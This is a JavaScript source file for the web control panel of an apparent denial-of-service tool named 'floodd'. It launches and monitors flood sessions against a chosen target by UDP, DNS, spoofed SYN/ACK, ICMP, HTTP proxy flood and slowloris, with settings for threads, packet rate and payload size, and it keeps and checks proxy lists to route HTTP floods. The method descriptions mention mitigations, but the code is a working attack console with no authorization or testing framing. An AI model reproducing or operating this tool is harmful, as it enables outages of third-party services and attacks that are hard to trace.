(() => {
  'use strict';

  const $ = (id) => document.getElementById(id);

  const LS = {
    token: 'floodd_token',
    proxyText: 'floodd.proxyText',
    checkText: 'floodd.checkText',
    checkTarget: 'floodd.checkTarget',
    checkTimeout: 'floodd.checkTimeout',
    checkNote: 'floodd.checkNote',
    sessions: 'floodd.sessions.v2',
    console: 'floodd.console.v1'
  };

  const MAX_LOG = 400;
  const MAX_LOCAL_SESSIONS = 30;
  const SPARK_LEN = 60;

  let token = localStorage.getItem(LS.token) || '';
  let busy = false;
  let lastPollOk = true;
  let polling = false;
  let persistTimer = 0;

  /** @type {Map<string, object>} */
  const sessions = new Map();
  let selected = '';
  /** @type {{t:number,msg:string,kind:string}[]} */
  let consoleLog = [];
  let maxSessions = 0;

  const methodDesc = {
    udp: 'Raw UDP datagrams with random payloads. Volume flood; mitigated by pps and bandwidth filters.',
    dns: 'UDP DNS queries with random transaction IDs and labels. Recursive query flood; mitigated by rate limits and response-rate limiting.',
    syn: 'Spoofed-source TCP SYN packets via raw sockets. Handshake exhaustion; mitigated by SYN cookies and ingress filtering.',
    ack: 'Spoofed-source TCP ACK packets via raw sockets. Filter and state-table pressure; mitigated by stateless ACLs.',
    icmp: 'ICMP echo requests with random payloads via raw sockets. Echo flood; mitigated by ICMP rate limits.',
    http: 'HTTP/1.1 keep-alive request flood through the proxy pool. L7 exhaustion; mitigated by WAFs and rate limits.',
    slowloris: 'Partial HTTP headers held open across many connections. Connection-pool exhaustion; mitigated by header timeouts and connection caps.'
  };

  const readJSON = (key, fallback) => {
    try {
      const raw = localStorage.getItem(key);
      if (!raw) return fallback;
      const val = JSON.parse(raw);
      return val == null ? fallback : val;
    } catch (_) {
      return fallback;
    }
  };

  const api = async (path, opts = {}) => {
    const headers = Object.assign({ 'Content-Type': 'application/json' }, opts.headers || {});
    if (token) headers.Authorization = 'Bearer ' + token;
    const res = await fetch(path, Object.assign({}, opts, { headers }));
    let data = null;
    try {
      data = await res.json();
    } catch (_) {
      data = null;
    }
    if (res.status === 401) {
      showTokenBar(true);
      throw new Error('unauthorized — enter the API token');
    }
    if (!res.ok || (data && data.ok === false)) {
      throw new Error((data && data.error) || ('HTTP ' + res.status));
    }
    return data || {};
  };

  const showTokenBar = (show) => {
    $('tokenBar').classList.toggle('hidden', !show);
  };

  const setTab = (tab) => {
    document.body.dataset.tab = tab;
    $('tabControl').classList.toggle('active', tab === 'control');
    $('tabProxy').classList.toggle('active', tab === 'proxy');
    $('tabLive').classList.toggle('active', tab === 'live');
    if (tab === 'live') requestAnimationFrame(() => drawSpark());
  };

  const fmtBytes = (n) => {
    if (n < 1024) return n.toFixed(0) + ' B/s';
    if (n < 1024 * 1024) return (n / 1024).toFixed(1) + ' KiB/s';
    if (n < 1024 * 1024 * 1024) return (n / 1048576).toFixed(1) + ' MiB/s';
    return (n / 1073741824).toFixed(2) + ' GiB/s';
  };

  const fmtDur = (s) => {
    s = Math.max(0, Math.floor(s));
    if (s < 60) return s + 's';
    const m = Math.floor(s / 60);
    if (m < 60) return m + 'm ' + String(s % 60).padStart(2, '0') + 's';
    return Math.floor(m / 60) + 'h ' + String(m % 60).padStart(2, '0') + 'm';
  };

  const fmtClock = (s) => {
    s = Math.max(0, Math.floor(s));
    const h = Math.floor(s / 3600);
    const m = Math.floor((s % 3600) / 60);
    const sec = s % 60;
    const mmss = String(m).padStart(2, '0') + ':' + String(sec).padStart(2, '0');
    return h > 0 ? h + ':' + mmss : mmss;
  };

  const stamp = (ms) => {
    const now = new Date(ms);
    return [now.getHours(), now.getMinutes(), now.getSeconds()]
      .map((n) => String(n).padStart(2, '0'))
      .join(':');
  };

  const blankStats = () => ({
    pps: 0, bps: 0, sent: 0, active: 0, errors: 0, elapsed_s: 0, bytes: 0
  });

  const zeroSpark = () => new Array(SPARK_LEN).fill(0);

  const normalizeLogs = (raw) => {
    if (!Array.isArray(raw)) return [];
    return raw
      .filter((e) => e && typeof e.msg === 'string')
      .slice(-MAX_LOG)
      .map((e) => ({
        t: Number(e.t) || Date.now(),
        msg: e.msg,
        kind: typeof e.kind === 'string' ? e.kind : ''
      }));
  };

  const makeSession = (id, method, target, port, durationS, createdAt) => ({
    id,
    method: String(method || ''),
    target: String(target || ''),
    port: Number(port) || 0,
    durationS: Number(durationS) || 0,
    createdAt: Number(createdAt) || Date.now(),
    running: false,
    finished: true,
    stats: blankStats(),
    spark: zeroSpark(),
    logs: []
  });

  const restoreSessions = () => {
    const arr = readJSON(LS.sessions, []);
    if (!Array.isArray(arr)) return;
    arr.forEach((raw) => {
      if (!raw || typeof raw.id !== 'string' || !raw.id) return;
      const sess = makeSession(raw.id, raw.method, raw.target, raw.port, raw.durationS, raw.createdAt);
      sess.running = false;
      sess.finished = true;
      sess.stats = Object.assign(blankStats(), raw.stats || {});
      if (Array.isArray(raw.spark) && raw.spark.length === SPARK_LEN) {
        sess.spark = raw.spark.map((v) => {
          const n = Number(v);
          return isFinite(n) ? n : 0;
        });
      }
      sess.logs = normalizeLogs(raw.logs);
      sessions.set(sess.id, sess);
    });
    const ordered = sessionsSorted();
    selected = ordered.length ? ordered[0].id : '';
  };

  const restoreConsole = () => {
    consoleLog = normalizeLogs(readJSON(LS.console, []));
    const box = $('syslog');
    box.textContent = '';
    consoleLog.forEach((entry) => appendLogEntry(box, entry));
    box.scrollTop = box.scrollHeight;
  };

  const sessionsSorted = () => {
    const arr = Array.from(sessions.values());
    arr.sort((a, b) => {
      if (a.running !== b.running) return a.running ? -1 : 1;
      return b.createdAt - a.createdAt;
    });
    return arr;
  };

  const persistNow = () => {
    try {
      const out = sessionsSorted().map((s) => ({
        id: s.id,
        method: s.method,
        target: s.target,
        port: s.port,
        durationS: s.durationS,
        createdAt: s.createdAt,
        stats: s.stats,
        spark: s.spark,
        logs: s.logs.slice(-MAX_LOG)
      }));
      localStorage.setItem(LS.sessions, JSON.stringify(out));
      localStorage.setItem(LS.console, JSON.stringify(consoleLog.slice(-MAX_LOG)));
    } catch (_) {
      /* quota exceeded — in-memory state still works */
    }
  };

  const persistSoon = () => {
    if (persistTimer) return;
    persistTimer = setTimeout(() => {
      persistTimer = 0;
      persistNow();
    }, 400);
  };

  const appendLogEntry = (box, entry) => {
    const line = document.createElement('div');
    line.className = 'log-line' + (entry.kind ? ' ' + entry.kind : '');
    line.textContent = stamp(entry.t) + '  ' + entry.msg;
    box.appendChild(line);
    while (box.childElementCount > MAX_LOG) box.removeChild(box.firstChild);
  };

  const pushLog = (sess, msg, kind) => {
    if (!sess) return;
    const entry = { t: Date.now(), msg: String(msg), kind: kind || '' };
    sess.logs.push(entry);
    if (sess.logs.length > MAX_LOG) sess.logs.splice(0, sess.logs.length - MAX_LOG);
    if (sess.id === selected) {
      const box = $('log');
      if (box.dataset.sess !== sess.id) {
        rebuildLog(sess);
      } else {
        appendLogEntry(box, entry);
        box.scrollTop = box.scrollHeight;
      }
    }
    persistSoon();
  };

  const pushConsole = (msg, kind) => {
    const entry = { t: Date.now(), msg: String(msg), kind: kind || '' };
    consoleLog.push(entry);
    if (consoleLog.length > MAX_LOG) consoleLog.splice(0, consoleLog.length - MAX_LOG);
    const box = $('syslog');
    appendLogEntry(box, entry);
    box.scrollTop = box.scrollHeight;
    persistSoon();
  };

  const rebuildLog = (sess) => {
    const box = $('log');
    box.textContent = '';
    box.dataset.sess = sess.id;
    sess.logs.forEach((entry) => appendLogEntry(box, entry));
    box.scrollTop = box.scrollHeight;
  };

  const drawSpark = () => {
    const sess = sessions.get(selected);
    const data = sess && sess.spark.length ? sess.spark : zeroSpark();
    const canvas = $('spark');
    const ctx = canvas.getContext('2d');
    const dpr = window.devicePixelRatio || 1;
    const w = canvas.clientWidth || 600;
    const h = 120;
    if (canvas.width !== Math.round(w * dpr) || canvas.height !== Math.round(h * dpr)) {
      canvas.width = Math.round(w * dpr);
      canvas.height = Math.round(h * dpr);
    }
    ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
    ctx.clearRect(0, 0, w, h);

    ctx.strokeStyle = 'rgba(255,255,255,0.07)';
    ctx.lineWidth = 1;
    for (let i = 1; i < 4; i++) {
      const y = Math.round((h / 4) * i) + 0.5;
      ctx.beginPath();
      ctx.moveTo(0, y);
      ctx.lineTo(w, y);
      ctx.stroke();
    }

    const max = Math.max(1, ...data);
    const step = w / (data.length - 1 || 1);
    ctx.beginPath();
    data.forEach((v, i) => {
      const x = i * step;
      const y = h - 4 - (v / max) * (h - 12);
      if (i === 0) ctx.moveTo(x, y);
      else ctx.lineTo(x, y);
    });
    ctx.strokeStyle = '#5ad1ff';
    ctx.lineWidth = 2;
    ctx.lineJoin = 'round';
    ctx.stroke();

    ctx.lineTo(w, h);
    ctx.lineTo(0, h);
    ctx.closePath();
    const grad = ctx.createLinearGradient(0, 0, 0, h);
    grad.addColorStop(0, 'rgba(90,209,255,0.20)');
    grad.addColorStop(1, 'rgba(90,209,255,0)');
    ctx.fillStyle = grad;
    ctx.fill();
  };

  const sessionLabel = (sess) => {
    return sess.method + ' → ' + sess.target + (sess.port ? ':' + sess.port : '');
  };

  const renderSessionList = () => {
    const list = $('sessionList');
    const arr = sessionsSorted();
    list.textContent = '';
    $('sessionEmpty').classList.toggle('hidden', arr.length !== 0);

    arr.forEach((sess) => {
      const item = document.createElement('div');
      item.className = 'session-item' + (sess.id === selected ? ' active' : '');
      item.setAttribute('role', 'button');
      item.tabIndex = 0;
      item.title = sess.id;
      item.addEventListener('click', () => selectSession(sess.id));
      item.addEventListener('keydown', (e) => {
        if (e.key === 'Enter' || e.key === ' ') {
          e.preventDefault();
          selectSession(sess.id);
        }
      });

      const dot = document.createElement('span');
      dot.className = 's-dot' + (sess.running ? ' running' : '');

      const main = document.createElement('span');
      main.className = 's-main';

      const title = document.createElement('span');
      title.className = 's-title';
      title.textContent = sess.method ? sessionLabel(sess) : sess.id;

      const sub = document.createElement('span');
      sub.className = 's-sub';
      const state = sess.running ? 'running' : 'stopped';
      sub.textContent = sess.id + ' · ' + state + ' · ' +
        (sess.stats.sent || 0) + ' sent · ' + fmtDur(sess.stats.elapsed_s || 0);

      const badge = document.createElement('span');
      badge.className = 's-badge' + (sess.running ? ' on' : '');
      badge.textContent = sess.running ? (sess.stats.pps || 0) + ' pps' : 'done';

      main.appendChild(title);
      main.appendChild(sub);
      item.appendChild(dot);
      item.appendChild(main);
      item.appendChild(badge);

      if (sess.running) {
        const stop = document.createElement('button');
        stop.type = 'button';
        stop.className = 's-stop';
        stop.textContent = 'stop';
        stop.disabled = busy;
        stop.addEventListener('click', (e) => {
          e.stopPropagation();
          stopSession(sess.id);
        });
        item.appendChild(stop);
      }

      list.appendChild(item);
    });
  };

  const renderSelected = () => {
    const sess = sessions.get(selected);
    if (!sess) {
      $('statPps').textContent = '0';
      $('statBps').textContent = fmtBytes(0);
      $('statSent').textContent = '0';
      $('statActive').textContent = '0';
      $('statErrors').textContent = '0';
      $('statElapsed').textContent = '0s';
      $('statMethod').textContent = '—';
      $('uptime').textContent = '00:00';
      $('logSess').textContent = '';
      $('sessionStopBtn').classList.add('hidden');
      const box = $('log');
      box.textContent = '';
      box.dataset.sess = '';
      drawSpark();
      return;
    }

    const st = sess.stats;
    $('statPps').textContent = String(st.pps || 0);
    $('statBps').textContent = fmtBytes(st.bps || 0);
    $('statSent').textContent = String(st.sent || 0);
    $('statActive').textContent = String(st.active || 0);
    $('statErrors').textContent = String(st.errors || 0);
    $('statElapsed').textContent = fmtDur(st.elapsed_s || 0);
    $('statMethod').textContent = sess.method ? sessionLabel(sess) : sess.id;
    $('uptime').textContent = fmtClock(st.elapsed_s || 0);
    $('logSess').textContent = sess.id + (sess.running ? ' · live' : ' · ended');
    $('sessionStopBtn').classList.toggle('hidden', !sess.running);

    if ($('log').dataset.sess !== sess.id) rebuildLog(sess);
    drawSpark();
  };

  const renderStatus = () => {
    const run = sessionsSorted().filter((s) => s.running);
    $('statusDot').className = 'dot ' + (run.length ? 'running' : 'idle');
    $('statusText').textContent = run.length
      ? run.length + ' running' + (maxSessions ? ' / ' + maxSessions : '')
      : 'idle';
    $('startBtn').disabled = busy;
    $('stopBtn').disabled = !run.length || busy;
    $('stopAllBtn').disabled = !run.length || busy;
    $('clearStoppedBtn').disabled = busy;
    const sel = sessions.get(selected);
    $('sessionStopBtn').disabled = busy || !sel || !sel.running;
    const listStops = $('sessionList').querySelectorAll('.s-stop');
    for (let i = 0; i < listStops.length; i++) listStops[i].disabled = busy;
  };

  const renderAll = () => {
    renderSessionList();
    renderSelected();
    renderStatus();
  };

  const selectSession = (id) => {
    if (!sessions.has(id)) return;
    selected = id;
    rebuildLog(sessions.get(id));
    renderAll();
    persistSoon();
  };

  const pruneSessions = () => {
    if (sessions.size <= MAX_LOCAL_SESSIONS) return;
    const removable = Array.from(sessions.values())
      .filter((s) => !s.running && s.id !== selected)
      .sort((a, b) => a.createdAt - b.createdAt);
    let over = sessions.size - MAX_LOCAL_SESSIONS;
    for (const sess of removable) {
      if (over <= 0) break;
      sessions.delete(sess.id);
      over--;
    }
  };

  const applySnapshot = (sess, snap) => {
    const wasRunning = sess.running;
    sess.running = !!snap.running;
    if (snap.method) sess.method = String(snap.method);
    if (snap.target) sess.target = String(snap.target);
    if (snap.port) sess.port = Number(snap.port) || 0;
    if (snap.duration_s) sess.durationS = Number(snap.duration_s) || 0;
    sess.finished = !sess.running;
    sess.stats = {
      pps: Number(snap.pps) || 0,
      bps: Number(snap.bps) || 0,
      sent: Number(snap.sent) || 0,
      active: Number(snap.active) || 0,
      errors: Number(snap.errors) || 0,
      elapsed_s: Number(snap.elapsed_s) || 0,
      bytes: Number(snap.bytes) || 0
    };
    sess.spark.push(sess.stats.pps);
    sess.spark.shift();
    if (wasRunning && !sess.running) {
      pushLog(sess,
        'session ended · ' + sess.stats.sent + ' sent · ' +
        sess.stats.errors + ' errors · ' + fmtDur(sess.stats.elapsed_s), 'ok');
    }
  };

  const pollSessions = async () => {
    if (polling) return;
    if (document.hidden) return;
    polling = true;
    try {
      const data = await api('/api/sessions');
      lastPollOk = true;
      maxSessions = Number(data.max) || maxSessions;
      const arr = Array.isArray(data.sessions) ? data.sessions : [];
      const seen = new Set();

      arr.forEach((snap) => {
        if (!snap || typeof snap.id !== 'string' || !snap.id) return;
        seen.add(snap.id);
        let sess = sessions.get(snap.id);
        if (!sess) {
          sess = makeSession(snap.id, snap.method, snap.target, snap.port, snap.duration_s, snap.started_ms);
          sessions.set(sess.id, sess);
          pushLog(sess, 'session recovered from server', 'ok');
          pushConsole('recovered session ' + sess.id + ' (' + sessionLabel(sess) + ')', 'ok');
        }
        applySnapshot(sess, snap);
      });

      sessions.forEach((sess) => {
        if (sess.running && !seen.has(sess.id)) {
          sess.running = false;
          sess.finished = true;
          pushLog(sess, 'session not found on server — marked stopped', 'error');
        }
      });

      pruneSessions();
      if (!sessions.has(selected)) {
        const first = sessionsSorted()[0];
        selected = first ? first.id : '';
      }
      renderAll();
      persistSoon();
    } catch (err) {
      if (lastPollOk) {
        lastPollOk = false;
        pushConsole('sessions: ' + err.message, 'error');
      }
    } finally {
      polling = false;
    }
  };

  const syncForm = () => {
    const method = $('method').value;
    $('methodDesc').textContent = methodDesc[method] || '';
    const http = method === 'http' || method === 'slowloris';
    $('httpOptions').classList.toggle('hidden', !http);
  };

  const startAttack = async () => {
    if (busy) return;
    $('formError').classList.add('hidden');
    const req = {
      target: $('target').value.trim(),
      port: Number($('port').value) || 0,
      method: $('method').value,
      duration_s: Number($('duration').value) || 0,
      threads: Number($('threads').value) || 0,
      pps: Number($('pps').value) || 0,
      payload_size: Number($('payload').value) || 0,
      use_tls: $('use_tls').checked,
      http_method: $('http_method').value,
      path: $('path').value.trim(),
      host_header: $('host_header').value.trim(),
      user_agent: $('user_agent').value.trim()
    };
    if (!req.target) {
      $('formError').textContent = 'target is required';
      $('formError').classList.remove('hidden');
      return;
    }
    busy = true;
    renderStatus();
    try {
      const data = await api('/api/attack', { method: 'POST', body: JSON.stringify(req) });
      const id = data.id || ('local-' + Date.now().toString(36));
      const sess = makeSession(id, req.method, req.target, req.port, req.duration_s, Date.now());
      sess.running = true;
      sess.finished = false;
      sessions.set(id, sess);
      selected = id;
      pushLog(sess, 'started ' + sessionLabel(sess), 'ok');
      pushConsole('started session ' + id + ' (' + sessionLabel(sess) + ')', 'ok');
      renderAll();
      persistSoon();
      if (window.matchMedia('(max-width: 900px)').matches) setTab('live');
      pollSessions();
    } catch (err) {
      $('formError').textContent = err.message;
      $('formError').classList.remove('hidden');
      pushConsole('start failed: ' + err.message, 'error');
    } finally {
      busy = false;
      renderStatus();
    }
  };

  const stopSession = async (id) => {
    if (busy) return;
    busy = true;
    renderStatus();
    try {
      await api('/api/stop', { method: 'POST', body: JSON.stringify({ id }) });
      const sess = sessions.get(id);
      if (sess) pushLog(sess, 'stop requested', '');
      pushConsole('stop requested for ' + (id || 'all sessions'), '');
      await pollSessions();
    } catch (err) {
      pushConsole('stop failed: ' + err.message, 'error');
    } finally {
      busy = false;
      renderStatus();
    }
  };

  const stopAll = async () => {
    if (busy) return;
    busy = true;
    renderStatus();
    try {
      await api('/api/stop', { method: 'POST', body: JSON.stringify({ id: '' }) });
      sessions.forEach((sess) => {
        if (sess.running) pushLog(sess, 'stop requested', '');
      });
      pushConsole('stop requested for all sessions', '');
      await pollSessions();
    } catch (err) {
      pushConsole('stop all failed: ' + err.message, 'error');
    } finally {
      busy = false;
      renderStatus();
    }
  };

  const clearStopped = async () => {
    if (busy) return;
    busy = true;
    renderStatus();
    try {
      const data = await api('/api/sessions/clear', {
        method: 'POST',
        body: JSON.stringify({ id: '' })
      });
      let removed = 0;
      Array.from(sessions.values()).forEach((sess) => {
        if (!sess.running) {
          sessions.delete(sess.id);
          removed++;
        }
      });
      if (!sessions.has(selected)) {
        const first = sessionsSorted()[0];
        selected = first ? first.id : '';
      }
      pushConsole('cleared ' + (Number(data.cleared) || removed) + ' stopped sessions', 'ok');
      renderAll();
      persistNow();
    } catch (err) {
      pushConsole('clear failed: ' + err.message, 'error');
    } finally {
      busy = false;
      renderStatus();
    }
  };

  const mergeAliveProxies = (lines) => {
    const box = $('proxyText');
    const seen = new Set(box.value.split('\n').map((s) => s.trim()).filter(Boolean));
    const add = lines.map((l) => l.trim()).filter((l) => l && !seen.has(l));
    if (!add.length) return;
    const head = box.value.replace(/\s+$/, '');
    box.value = (head ? head + '\n' : '') + add.join('\n');
    localStorage.setItem(LS.proxyText, box.value);
  };

  const applyProxies = async () => {
    try {
      const data = await api('/api/proxies', {
        method: 'POST',
        body: JSON.stringify({ text: $('proxyText').value })
      });
      localStorage.setItem(LS.proxyText, $('proxyText').value);
      $('proxyCount').textContent = String(data.count || 0);
      $('proxyResult').textContent = (data.count || 0) + ' valid · ' + (data.invalid || 0) + ' invalid';
      pushConsole('proxy pool: ' + (data.count || 0) + ' valid, ' + (data.invalid || 0) + ' invalid', 'ok');
    } catch (err) {
      $('proxyResult').textContent = err.message;
      pushConsole('proxy update failed: ' + err.message, 'error');
    }
  };

  const checkProxies = async () => {
    const text = $('checkText').value.trim();
    if (!text) {
      $('checkResult').textContent = 'paste proxies first';
      return;
    }
    $('checkBtn').disabled = true;
    $('checkResult').textContent = 'checking…';
    try {
      const data = await api('/api/proxies/check', {
        method: 'POST',
        body: JSON.stringify({
          text,
          target: $('checkTarget').value.trim(),
          timeout_ms: Number($('checkTimeout').value) || 6000
        })
      });
      const results = data.results || [];
      const alive = results.filter((r) => r.alive).map((r) => r.line);
      const dead = results.filter((r) => !r.alive);
      mergeAliveProxies(alive);
      const note = alive.length + ' alive · ' + dead.length + ' dead · ' + (data.invalid || 0) + ' invalid';
      $('checkResult').textContent = note;
      localStorage.setItem(LS.checkNote, note);
      pushConsole(
        'proxy check: ' + alive.length + ' alive, ' + dead.length + ' dead, ' + (data.invalid || 0) + ' invalid',
        alive.length ? 'ok' : 'error'
      );
      dead.slice(0, 15).forEach((r) => pushConsole('dead: ' + r.line + ' — ' + (r.error || 'no tunnel'), 'error'));
      if (dead.length > 15) pushConsole('… ' + (dead.length - 15) + ' more dead', 'error');
    } catch (err) {
      $('checkResult').textContent = err.message;
      pushConsole('proxy check failed: ' + err.message, 'error');
    } finally {
      $('checkBtn').disabled = false;
    }
  };

  const saveToken = () => {
    token = $('tokenInput').value.trim();
    if (token) localStorage.setItem(LS.token, token);
    else localStorage.removeItem(LS.token);
    showTokenBar(false);
    lastPollOk = true;
    pushConsole(token ? 'token stored' : 'token cleared', '');
    api('/api/proxies')
      .then((d) => { $('proxyCount').textContent = String(d.count || 0); })
      .catch(() => {});
    pollSessions();
  };

  const bindField = (id, key) => {
    const el = $(id);
    el.value = localStorage.getItem(key) || el.value;
    el.addEventListener('input', () => localStorage.setItem(key, el.value));
  };

  const init = async () => {
    $('tokenInput').value = token;
    restoreSessions();
    restoreConsole();
    restorePersistedFields();

    $('method').addEventListener('change', syncForm);
    $('attackForm').addEventListener('submit', (e) => e.preventDefault());
    $('startBtn').addEventListener('click', startAttack);
    $('stopBtn').addEventListener('click', stopAll);
    $('stopAllBtn').addEventListener('click', stopAll);
    $('sessionStopBtn').addEventListener('click', () => {
      const sess = sessions.get(selected);
      if (sess && sess.running) stopSession(sess.id);
    });
    $('clearStoppedBtn').addEventListener('click', clearStopped);
    $('proxyApply').addEventListener('click', applyProxies);
    $('checkBtn').addEventListener('click', checkProxies);
    $('tokenSave').addEventListener('click', saveToken);
    $('logClear').addEventListener('click', () => {
      const sess = sessions.get(selected);
      if (!sess) return;
      sess.logs = [];
      rebuildLog(sess);
      persistNow();
    });
    $('sysClear').addEventListener('click', () => {
      consoleLog = [];
      $('syslog').textContent = '';
      persistNow();
    });
    $('tabControl').addEventListener('click', () => setTab('control'));
    $('tabProxy').addEventListener('click', () => setTab('proxy'));
    $('tabLive').addEventListener('click', () => setTab('live'));
    $('tokenInput').addEventListener('keydown', (e) => {
      if (e.key === 'Enter') saveToken();
    });
    $('proxyText').addEventListener('input', () => localStorage.setItem(LS.proxyText, $('proxyText').value));
    $('checkText').addEventListener('input', () => localStorage.setItem(LS.checkText, $('checkText').value));
    $('checkTarget').addEventListener('input', () => localStorage.setItem(LS.checkTarget, $('checkTarget').value));
    $('checkTimeout').addEventListener('input', () => localStorage.setItem(LS.checkTimeout, $('checkTimeout').value));

    syncForm();
    setTab('control');
    renderAll();
    drawSpark();
    pushConsole('console ready', '');

    try {
      const d = await api('/api/proxies');
      $('proxyCount').textContent = String(d.count || 0);
      showTokenBar(false);
    } catch (err) {
      pushConsole(err.message, 'error');
    }
    pollSessions();
    setInterval(pollSessions, 1000);
    window.addEventListener('resize', drawSpark);
    document.addEventListener('visibilitychange', () => {
      if (!document.hidden) pollSessions();
    });
    window.addEventListener('beforeunload', persistNow);
    window.addEventListener('pagehide', persistNow);
  };

  const restorePersistedFields = () => {
    const proxy = localStorage.getItem(LS.proxyText);
    if (proxy != null) $('proxyText').value = proxy;
    const check = localStorage.getItem(LS.checkText);
    if (check != null) $('checkText').value = check;
    const target = localStorage.getItem(LS.checkTarget);
    if (target != null) $('checkTarget').value = target;
    const timeout = localStorage.getItem(LS.checkTimeout);
    if (timeout != null) $('checkTimeout').value = timeout;
    const note = localStorage.getItem(LS.checkNote);
    if (note) $('checkResult').textContent = note;
  };

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', init);
  } else {
    init();
  }
})();
